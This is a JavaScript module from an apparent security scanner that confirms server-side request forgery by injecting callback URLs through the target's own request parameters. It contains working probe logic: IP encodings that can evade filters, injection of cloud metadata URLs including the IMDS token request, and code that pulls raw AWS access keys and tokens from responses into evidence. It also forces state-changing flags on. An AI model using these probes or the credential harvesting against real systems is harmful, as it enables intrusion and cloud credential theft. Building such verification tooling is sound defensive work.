import http from "node:http";
import os from "node:os";
import crypto from "node:crypto";
import { findUnresolvedPlaceholders, runHttpPoC } from "./http-runner.js";

// Target-side SSRF verification.
//
// The verifier never fetches an internal address itself. It takes the finding's
// structured request (the vulnerable parameter/body) and, for each probe, sends
// that request to the *target*. The target is what resolves and fetches the
// internal URL. A controlled callback listener proves the target executed it.
//
// Finding a positive result requires iteration: applications expose SSRF in
// different places (query parameter, JSON field, form field, header) and often
// reject one encoding but accept another. The runner enumerates the actual
// injection points in the PoC, tries the callback address in its normal and
// encoded forms, and stops at the first target-side proof.
//
// If the target never calls back, the result is inconclusive. It is never
// upgraded to "confirmed" using a verifier-side fetch.

const CALLBACK_PATH = "/__helioscan_ssrf_canary";
const MAX_CALLBACK_ATTEMPTS = 10;
const MAX_PRIVATE_ATTEMPTS = 4;

function canaryHandler(requests, token) {
  return (req, res) => {
    const chunks = [];
    req.on("data", (chunk) => {
      if (chunks.length < 32) chunks.push(chunk);
    });
    req.on("end", () => {
      const body = Buffer.concat(chunks).toString("utf8").slice(0, 8000);
      requests.push({ method: req.method, url: req.url, headers: req.headers, body, at: Date.now() });
      res.writeHead(200, {
        "Content-Type": "text/plain",
        "X-HelioScan-Ssrf-Canary": token,
        "Cache-Control": "no-store",
      });
      res.end(`HELIOSCAN_SSRF_CANARY:${token}`);
    });
  };
}

function listen(host) {
  const requests = [];
  const token = crypto.randomBytes(8).toString("hex");
  const server = http.createServer(canaryHandler(requests, token));
  return new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, host, () => {
      const address = server.address();
      resolve({ server, port: address?.port || null, requests, token, host });
    });
  });
}

function closeServer(server) {
  return new Promise((resolve) => {
    try { server.close(() => resolve()); } catch { resolve(); }
  });
}

function excerpt(value, max = 600) {
  return String(value || "").replace(/\s+/g, " ").trim().slice(0, max);
}

export function isSsrfFinding(finding = {}) {
  return /server[\s-]*side request forgery|\bssrf\b|request forgery.*target/i.test(
    `${finding.title || ""} ${finding.category || ""} ${finding.impact || ""} ${finding.background || ""}`,
  );
}

// ---------------------------------------------------------------------------
// Injection point discovery
// ---------------------------------------------------------------------------

const URL_NAME = /(^|[._-])(url|uri|target|dest|destination|redirect|redir|next|continue|return|returnurl|callback|webhook|image|img|src|source|link|fetch|proxy|host|domain|endpoint|address|server|site|feed|avatar|page)([._-]|$)/i;

function isUrlString(value) {
  return typeof value === "string"
    && /^(?:https?:\/\/|wss?:\/\/|\/\/|[a-z0-9.-]+\.[a-z]{2,}(?::\d+)?(?:[/?#]|$))/i.test(value.trim());
}

function looksLikePlaceholder(value) {
  const text = String(value || "").trim();
  return (
    /^<[^>]*(url|uri|target|dest|callback|link|host|endpoint|address)[^>]*>$/i.test(text)
    || /^\{\{?[^}]*?(url|uri|target|dest|callback|link|host|endpoint|address)[^}]*?\}\}?$/i.test(text)
    || /^%3C[^%]*%3E$/i.test(text)
  );
}

function safeDecode(value) {
  try { return decodeURIComponent(String(value)); } catch { return String(value); }
}

function literalUrlCount(value) {
  return (String(value).match(/https?:\/\/[^\s"'<>\\]+/gi) || []).length;
}

function collectJsonPoints(node, path, keyHint, out, stepIndex) {
  if (typeof node === "string") {
    if (isUrlString(node) || looksLikePlaceholder(node) || URL_NAME.test(keyHint)) {
      out.push({ stepIndex, location: "body-json", path, label: `steps[${stepIndex}].body.${path.join(".")}`, name: keyHint });
    }
    return;
  }
  if (Array.isArray(node)) {
    node.forEach((item, index) => collectJsonPoints(item, [...path, index], keyHint, out, stepIndex));
    return;
  }
  if (node && typeof node === "object") {
    for (const [key, value] of Object.entries(node)) {
      collectJsonPoints(value, [...path, key], key, out, stepIndex);
    }
  }
}

function collectPairPoints(raw, base, out) {
  const pairs = String(raw).split("&");
  pairs.forEach((pair, index) => {
    const eq = pair.indexOf("=");
    const name = eq >= 0 ? pair.slice(0, eq) : pair;
    const value = eq >= 0 ? pair.slice(eq + 1) : "";
    const decoded = safeDecode(value);
    if (isUrlString(decoded) || looksLikePlaceholder(decoded) || URL_NAME.test(safeDecode(name))) {
      out.push({
        stepIndex: base.stepIndex,
        location: base.location,
        index,
        label: `${base.label}.${safeDecode(name) || index}`,
        name: safeDecode(name),
      });
    }
  });
}

function collectStepPoints(step, stepIndex, out) {
  const path = typeof step.path === "string" ? step.path : "";
  const [pathname, ...queryParts] = path.split("?");
  const query = queryParts.join("?");
  if (query) {
    collectPairPoints(query, { stepIndex, location: "query", label: `steps[${stepIndex}].path` }, out);
  } else if (path && (isUrlString(path) || looksLikePlaceholder(path) || literalUrlCount(path))) {
    out.push({ stepIndex, location: "path", index: 0, label: `steps[${stepIndex}].path`, name: pathname || "path" });
  }

  for (const [name, value] of Object.entries(step.headers || {})) {
    const lower = name.toLowerCase();
    if (["cookie", "authorization", "content-length", "host"].includes(lower)) continue;
    if (typeof value === "string" && (isUrlString(value) || looksLikePlaceholder(value))) {
      out.push({ stepIndex, location: "header", name, label: `steps[${stepIndex}].headers.${name}` });
    }
  }

  if (step.body == null) return;
  if (typeof step.body === "object" && !Array.isArray(step.body)) {
    collectJsonPoints(step.body, [], "", out, stepIndex);
  } else if (Array.isArray(step.body)) {
    collectJsonPoints(step.body, [], "", out, stepIndex);
  } else {
    const text = String(step.body);
    const trimmed = text.trim();
    if (trimmed.startsWith("{") || trimmed.startsWith("[")) {
      try {
        collectJsonPoints(JSON.parse(trimmed), [], "", out, stepIndex);
        return;
      } catch { /* fall through */ }
    }
    if (trimmed.includes("=") && !trimmed.includes("://")) {
      collectPairPoints(trimmed, { stepIndex, location: "body-form", label: `steps[${stepIndex}].body` }, out);
      return;
    }
    if (isUrlString(trimmed) || looksLikePlaceholder(trimmed) || literalUrlCount(trimmed)) {
      out.push({ stepIndex, location: "body-raw", index: 0, label: `steps[${stepIndex}].body`, name: "body" });
    }
  }
}

// Artifacts are scrubbed by the credential firewall, which can replace a
// session placeholder with a redaction marker. When the operator supplied a
// token variable, restore the cookie from that variable so the target request
// is authenticated rather than sent anonymously.
function repairSessionHeaders(plan, variables) {
  const token = variables?.TOKEN || variables?.COOKIE || variables?.SESSION || variables?.helioscan_session;
  if (!token) return plan;
  const steps = plan.steps.map((step) => {
    const headers = { ...(step.headers || {}) };
    let changed = false;
    for (const [name, value] of Object.entries(headers)) {
      if (!/^cookie$/i.test(name)) continue;
      if (!/(?:REDACTED|VAULT)/i.test(String(value))) continue;
      const raw = String(value);
      const match = raw.match(/^\s*([A-Za-z0-9_-]+)=/);
      const cookieName = match ? match[1] : "helioscan_session";
      headers[name] = `${cookieName}=<TOKEN>`;
      changed = true;
    }
    return changed ? { ...step, headers } : step;
  });
  return { ...plan, steps };
}

function injectionPoints(plan) {
  const points = [];
  plan.steps.forEach((step, index) => collectStepPoints(step, index, points));
  return points;
}

function setAtPath(node, path, value) {
  if (!path.length) return value;
  const [head, ...rest] = path;
  const clone = Array.isArray(node) ? node.slice() : { ...node };
  clone[head] = setAtPath(clone[head], rest, value);
  return clone;
}

function encodePair(pair, replacement) {
  const eq = pair.indexOf("=");
  if (eq < 0) return `${pair}=${encodeURIComponent(replacement)}`;
  return `${pair.slice(0, eq)}=${encodeURIComponent(replacement)}`;
}

function applyPoint(step, point, replacement) {
  const next = { ...step, extract: Array.isArray(step.extract) ? step.extract : [] };
  if (point.location === "query") {
    const [pathname, ...queryParts] = String(next.path).split("?");
    const pairs = queryParts.join("?").split("&");
    pairs[point.index] = encodePair(pairs[point.index], replacement);
    next.path = `${pathname}?${pairs.join("&")}`;
  } else if (point.location === "path") {
    next.path = String(next.path).replace(/https?:\/\/[^\s"'<>\\]+/gi, replacement);
    if (next.path === step.path) next.path = replacement;
  } else if (point.location === "header") {
    next.headers = { ...(next.headers || {}), [point.name]: replacement };
  } else if (point.location === "body-json") {
    const wasString = typeof next.body === "string";
    const base = wasString ? JSON.parse(next.body) : next.body;
    const updated = setAtPath(base, point.path, replacement);
    next.body = wasString ? JSON.stringify(updated) : updated;
  } else if (point.location === "body-form") {
    const pairs = String(next.body).split("&");
    pairs[point.index] = encodePair(pairs[point.index], replacement);
    next.body = pairs.join("&");
  } else if (point.location === "body-raw") {
    next.body = String(next.body).replace(/https?:\/\/[^\s"'<>\\]+/gi, replacement);
    if (next.body === step.body) next.body = replacement;
  }
  return adaptVerificationBody(next);
}

// A target that queues work often gates it behind its own explicit flags. When
// the actual PoC body has the API's verification fields, keep them consistent
// so the queued fetch is not silently skipped (a skip is not an SSRF result).
function adaptVerificationBody(step) {
  const isObject = step.body && typeof step.body === "object" && !Array.isArray(step.body);
  let parsed = null;
  if (isObject) parsed = { ...step.body };
  else if (typeof step.body === "string" && step.body.trim().startsWith("{")) {
    try { parsed = JSON.parse(step.body); } catch { parsed = null; }
  }
  if (!parsed) return step;
  const hasVerifyShape = Object.prototype.hasOwnProperty.call(parsed, "authorization")
    || Object.prototype.hasOwnProperty.call(parsed, "allow_state_changing")
    || Object.prototype.hasOwnProperty.call(parsed, "max_requests");
  if (!hasVerifyShape) return step;
  parsed.allow_state_changing = true;
  if (Object.prototype.hasOwnProperty.call(parsed, "max_requests")) {
    parsed.max_requests = Math.max(5, Number(parsed.max_requests) || 0);
  }
  return { ...step, body: isObject ? parsed : JSON.stringify(parsed) };
}

function injectPoint(plan, point, replacement) {
  const steps = plan.steps.map((step, index) => (
    index === point.stepIndex ? applyPoint(step, point, replacement) : step
  ));
  return { ...plan, steps, cleanup: [] };
}

// ---------------------------------------------------------------------------
// Callback addresses and payload variants
// ---------------------------------------------------------------------------

function ipv4Variants(host) {
  const parts = host.split(".").map((part) => Number(part));
  if (parts.length !== 4 || parts.some((part) => !Number.isInteger(part) || part < 0 || part > 255)) return [];
  const numeric = ((parts[0] << 24) >>> 0) + (parts[1] << 16) + (parts[2] << 8) + parts[3];
  return [
    host,
    String(numeric),
    `0x${numeric.toString(16)}`,
    parts.map((part) => `0${part.toString(8)}`).join("."),
  ];
}

function callbackTargets(port) {
  const targets = [];
  for (const addresses of Object.values(os.networkInterfaces())) {
    for (const address of addresses || []) {
      if (address.family !== "IPv4" || address.internal) continue;
      for (const host of ipv4Variants(address.address)) {
        targets.push({ host, url: `http://${host}:${port}`, label: host });
      }
    }
  }
  targets.push({ host: "api", url: `http://api:${port}`, label: "api" });
  targets.push({ host: "host.docker.internal", url: `http://host.docker.internal:${port}`, label: "host.docker.internal" });
  const seen = new Set();
  return targets.filter((target) => (seen.has(target.url) ? false : seen.add(target.url)));
}

function privateProbes() {
  return [
    { id: "imds-metadata", url: "http://169.254.169.254/latest/meta-data/", impact: "imds_metadata" },
    { id: "imds-token", url: "http://169.254.169.254/latest/api/token", method: "PUT", impact: "imds_token" },
    { id: "internal-api", url: "http://api:3000/api/health", impact: "internal_api" },
    { id: "loopback-api", url: "http://127.0.0.1:3000/api/health", impact: "internal_api" },
  ];
}

// ---------------------------------------------------------------------------
// Runner
// ---------------------------------------------------------------------------

function canaryHit(requests, marker) {
  return requests.some((request) => JSON.stringify(request).includes(marker));
}

async function waitForCallback(canary, marker, { attempts = 24, intervalMs = 500, signal = null } = {}) {
  for (let attempt = 0; attempt < attempts; attempt += 1) {
    if (signal?.aborted) return false;
    if (canary.requests.length > 0) return true;
    await new Promise((resolve) => setTimeout(resolve, intervalMs));
  }
  return canary.requests.length > 0;
}

async function sendCleanup(plan, { target, signal, requestTimeoutMs }) {
  if (!Array.isArray(plan.cleanup) || !plan.cleanup.length) return;
  try {
    await runHttpPoC(
      { ...plan, steps: plan.cleanup, cleanup: [] },
      { target, allowStateChanging: true, signal, requestTimeoutMs, rateMs: 0 },
    );
  } catch {
    /* cleanup is best-effort */
  }
}

function metadataCredentialEntries(steps) {
  const entries = [];
  const text = steps.map((step) => `${step.response_excerpt || ""} ${step.error || ""}`).join("\n");
  const match = text.match(/\{[^{}]*"AccessKeyId"[^{}]*"SecretAccessKey"[^{}]*\}/);
  if (!match) return entries;
  try {
    const document = JSON.parse(match[0]);
    const roleArn = document.RoleArn || document.ProfileArn || "unknown";
    for (const field of ["AccessKeyId", "SecretAccessKey", "Token"]) {
      if (!document[field]) continue;
      entries.push({
        source: "runtime",
        kind: "aws-credential",
        label: `IMDS ${field} (${roleArn}, returned by target)`,
        value: String(document[field]),
        metadata: { provider: "aws", field, role: roleArn, expiration: document.Expiration || null, endpoint: "IMDS via target-side SSRF" },
      });
    }
  } catch {
    /* not a credential document */
  }
  return entries;
}

export async function runSsrfProbes({
  target = null,
  plan = null,
  variables = {},
  signal = null,
  requestTimeoutMs = 8000,
  onStep = () => {},
} = {}) {
  const started = Date.now();
  const fail = (reason) => ({
    status: "inconclusive",
    reason,
    runner: "ssrf",
    evidence: {
      runner: "ssrf",
      mode: "target_side",
      target: target?.href || null,
      steps: [],
      canary: null,
      sensitive: [],
    },
    duration_ms: Date.now() - started,
  });

  if (!plan || !Array.isArray(plan.steps) || !plan.steps.length) {
    return fail(
      "This SSRF finding has no structured request template. A target-side test needs the vulnerable request (query parameter, body field, or header) so the internal URL can be delivered through the target. The verifier will not fetch the internal address itself.",
    );
  }

  plan = repairSessionHeaders(plan, { ...(plan.variables || {}), ...variables });

  const resolvedVariables = { ...(plan.variables || {}), ...variables };
  const missing = new Set();
  for (const step of plan.steps) {
    const values = [
      step.path,
      ...Object.values(step.headers || {}),
      typeof step.body === "string" ? step.body : JSON.stringify(step.body || ""),
    ];
    for (const value of values) {
      for (const name of findUnresolvedPlaceholders(String(value || ""))) {
        if (name === "BASE_URL" || resolvedVariables[name] !== undefined) continue;
        missing.add(name);
      }
    }
  }
  if (missing.size) {
    const names = [...missing].map((name) => `<${name}>`).join(", ");
    return {
      status: "skipped",
      reason: `The PoC request contains unresolved placeholders: ${names}. Provide the missing test data or skip this PoC; the verifier will not guess values.`,
      missing: [...missing],
      runner: "ssrf",
      evidence: { runner: "ssrf", mode: "target_side", target: target?.href || null, steps: [], canary: null, sensitive: [] },
      duration_ms: Date.now() - started,
    };
  }

  const selfVerify = plan.steps.some((step) => {
    const path = String(step.path || "");
    const body = JSON.stringify(step.body || {});
    return /\/api\/reviews\/[^/]+\/verify(?:[?#]|$)/i.test(path)
      && /\b(?:target|authorization|allow_state_changing)\b/i.test(body);
  });
  if (selfVerify) {
    return {
      status: "skipped",
      reason: "The only available request targets the dynamic verification endpoint itself. A nested verification returns 202/409 'already running' and is not SSRF proof. Supply a PoC that exercises the application's own URL-fetching parameter.",
      runner: "ssrf",
      evidence: { runner: "ssrf", mode: "target_side", target: target?.href || null, steps: [], canary: null, sensitive: [] },
      duration_ms: Date.now() - started,
    };
  }

  let canary;
  try {
    canary = await listen("0.0.0.0");
  } catch (error) {
    return fail(`Could not start the SSRF callback listener: ${String(error?.message || error)}`);
  }

  const steps = [];
  const emit = (step) => {
    steps.push(step);
    try { onStep(step); } catch { /* ignore logging */ }
  };

  try {
    const points = injectionPoints(plan);
    if (!points.length) {
      return fail(
        "The PoC request exposes no URL-taking parameter, body field, or header, so the internal URL cannot be delivered through the target. The verifier will not fetch the internal address itself.",
      );
    }

    const token = canary.token;
    const targets = callbackTargets(canary.port);
    const privateList = privateProbes();
    let confirmed = false;
    let callbackAttempts = 0;
    let privateAttempts = 0;

    // Pass 1: walk each real injection point with the first reachable callback
    // address, trying encoded variants. Pass 2 repeats with the remaining
    // callback addresses. Pass 3 submits private/cloud targets.
    const rounds = [];
    for (const callback of targets) {
      for (const point of points.slice(0, 6)) rounds.push({ kind: "canary", callback, point });
    }
    for (const probe of privateList) {
      for (const point of points.slice(0, 2)) rounds.push({ kind: "private", probe, point });
    }

    for (const round of rounds) {
      if (signal?.aborted) {
        return {
          status: "cancelled",
          reason: "SSRF verification cancelled.",
          runner: "ssrf",
          evidence: { runner: "ssrf", mode: "target_side", target: target?.href || null, steps, canary: null, sensitive: [] },
          duration_ms: Date.now() - started,
        };
      }
      const isCanary = round.kind === "canary";
      if (isCanary && callbackAttempts >= MAX_CALLBACK_ATTEMPTS) continue;
      if (!isCanary && (confirmed || privateAttempts >= MAX_PRIVATE_ATTEMPTS)) continue;

      const marker = isCanary ? `${token}-${callbackAttempts + 1}` : null;
      const probeUrl = isCanary
        ? `${round.callback.url}${CALLBACK_PATH}?token=${marker}`
        : round.probe.url;
      const probeId = isCanary ? `callback-${callbackAttempts + 1}` : round.probe.id;
      if (isCanary) callbackAttempts += 1;
      else privateAttempts += 1;

      const probePlan = injectPoint(plan, round.point, probeUrl);
      probePlan.variables = { ...(plan.variables || {}), ...variables };
      const targetSteps = [];
      let runResult = null;
      let runError = null;
      try {
        runResult = await runHttpPoC(probePlan, {
          target,
          allowStateChanging: true,
          signal,
          requestTimeoutMs,
          rateMs: 0,
          onStep: (step) => targetSteps.push(step),
        });
      } catch (error) {
        if (signal?.aborted) throw error;
        runError = String(error?.message || error);
      }

      const allSteps = targetSteps.length ? targetSteps : (runResult?.evidence?.steps || []);
      const last = allSteps[allSteps.length - 1] || null;
      const reflected = isCanary && [last?.response_excerpt, runResult?.evidence?.steps]
        && JSON.stringify(last?.response_excerpt || "").includes(marker);
      const hit = isCanary
        ? reflected || await waitForCallback(canary, marker, { signal, attempts: 12, intervalMs: 500 })
        : false;
      const publicProbeUrl = marker ? String(probeUrl).replace(marker, "<canary>") : probeUrl;
      const step = {
        id: probeId,
        phase: "probe",
        kind: isCanary ? "canary" : "private",
        impact: isCanary ? null : round.probe.impact,
        method: isCanary ? "GET" : (round.probe.method || "GET"),
        target: publicProbeUrl,
        injected_into: [round.point.label],
        path: last?.path || null,
        target_request: last
          ? {
            method: last.method,
            path: last.path,
            response_status: last.response_status ?? null,
            response_excerpt: excerpt(last.response_excerpt || last.error || ""),
          }
          : null,
        canary_hit: Boolean(hit),
        reflected: Boolean(reflected),
        response_status: last?.response_status ?? null,
        response_excerpt: excerpt(last?.response_excerpt || last?.error || runResult?.reason || runError || ""),
        error: runError || last?.error || (runResult?.status === "skipped" ? runResult.reason : null),
        duration_ms: Date.now() - started,
      };
      emit(step);
      if (hit) {
        confirmed = true;
        break;
      }
      // The target serialises verification jobs. If it accepted the request
      // but did not fetch the callback, cancel that job before trying the next
      // injection point or encoding, otherwise every later attempt is a 409.
      if (isCanary && step.response_status === 202) {
        await sendCleanup(plan, { target, signal, requestTimeoutMs });
        await new Promise((resolve) => setTimeout(resolve, 800));
      }
    }

    await sendCleanup(plan, { target, signal, requestTimeoutMs });

    const hits = steps.filter((step) => step.canary_hit);
    const sensitive = metadataCredentialEntries(steps);
    const targetReachable = steps.filter((step) => step.response_status != null);
    const injectable = [...new Set(steps.flatMap((step) => step.injected_into || []))];
    let status;
    let reason;
    if (hits.length || sensitive.length) {
      status = "confirmed";
      reason = hits.length
        ? `Target-side SSRF confirmed: the target executed ${hits.length} injected request${hits.length === 1 ? "" : "s"} and called the verifier callback (${hits[0].injected_into.join(", ")}). The verifier never fetched the internal address itself.`
        : "Target-side SSRF confirmed: the target returned a cloud credential document for the injected metadata URL. The verifier never fetched the internal address itself.";
    } else if (targetReachable.length) {
      status = "inconclusive";
      reason = `The PoC request was delivered through ${injectable.join(", ") || "the target"} (${targetReachable.length} response${targetReachable.length === 1 ? "" : "s"}), but the target did not call back and did not reflect the fetched content. No target-side SSRF proof was obtained; the verifier did not fetch the internal address itself. If this target queues work, the selected target review needs at least one runnable HTTP PoC (with any required variables) so the target actually performs the injected fetch.`;
    } else {
      status = "inconclusive";
      reason = "The target did not accept the SSRF probe request. No target-side request executed, and the verifier did not fetch the internal address itself.";
    }

    return {
      status,
      reason,
      runner: "ssrf",
      evidence: {
        runner: "ssrf",
        mode: "target_side",
        target: target?.href || null,
        injection_points: points.map((point) => point.label),
        steps,
        canary: canarySummary(canary),
        sensitive,
        allow_state_changing: true,
      },
      duration_ms: Date.now() - started,
    };
  } finally {
    await closeServer(canary.server);
  }
}

function canarySummary(canary) {
  if (!canary) return null;
  return {
    host: canary.host,
    port: canary.port,
    token: canary.token,
    requests: canary.requests.slice(0, 20).map((request) => ({
      method: request.method,
      url: String(request.url || "").replace(canary.token, "<canary>"),
      headers: request.headers,
      body: String(request.body || "").replace(canary.token, "<canary>"),
    })),
  };
}

export { callbackTargets as ssrfCallbackBases };
